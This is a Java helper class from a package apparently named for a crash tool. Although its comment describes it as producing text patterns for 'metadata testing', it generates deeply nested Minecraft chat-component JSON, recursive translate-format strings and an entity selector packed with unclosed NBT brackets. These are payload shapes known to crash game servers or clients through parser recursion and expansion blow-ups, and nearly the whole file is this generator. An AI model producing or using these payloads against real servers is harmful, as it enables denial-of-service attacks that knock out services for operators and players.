package com.baosmp.baocrashv10.helpers;

import java.util.Collections;
import java.util.Locale;

/**
 * PatternHelper — generates nested text patterns for metadata testing.
 * Types: boost1, boost2, modern1, modern2, hard, default
 */
public class PatternHelper {

    public enum PatternType { BOOST1, BOOST2, MODERN1, MODERN2, HARD, DEFAULT }

    public static String generate(int levels, String typeName) {
        PatternType type;
        try { type = PatternType.valueOf(typeName.toUpperCase(Locale.ROOT)); }
        catch (Exception e) { type = PatternType.DEFAULT; }

        return switch (type) {
            case BOOST1 -> "{" + "extra:[{".repeat(levels) + "text:م}],".repeat(levels) + "text:م}";
            case BOOST2 -> "{" + "\"extra\":[{".repeat(levels) + "\"text\":\"م\"}],".repeat(levels) + "\"text\":\"م\"}";
            case MODERN1 -> {
                String s = "{translate:chat.type.text,with:[{text:م}]}";
                for (int i = 0; i < levels; i++)
                    s = s.replace("text:م", "translate:chat.type.text,with:[{text:م}]");
                yield s;
            }
            case MODERN2 -> {
                String s = "{\"translate\":\"chat.type.text\",\"with\":[{\"text\":\"م\"}]}";
                for (int i = 0; i < levels; i++)
                    s = s.replace("\"text\":\"م\"", "\"translate\":\"chat.type.text\",\"with\":[{\"text\":\"م\"}]");
                yield s;
            }
            case HARD -> {
                String inner = "\"..\"";
                for (int i = 0; i < levels; i++)
                    inner = String.format("{\"translate\":\"%%1$s\",\"with\":[%s]}", inner);
                yield inner;
            }
            default -> ".".repeat(levels);
        };
    }

    public static String tagSelector(int chars) {
        return " @e[nbt={\"a\":" + String.join("", Collections.nCopies(chars, "[")) + "}]";
    }

    /** Cap output length to avoid overflows in protocol. */
    public static String cap(String s, int maxLen) {
        if (s == null) return "";
        return s.length() > maxLen ? s.substring(0, maxLen) : s;
    }
}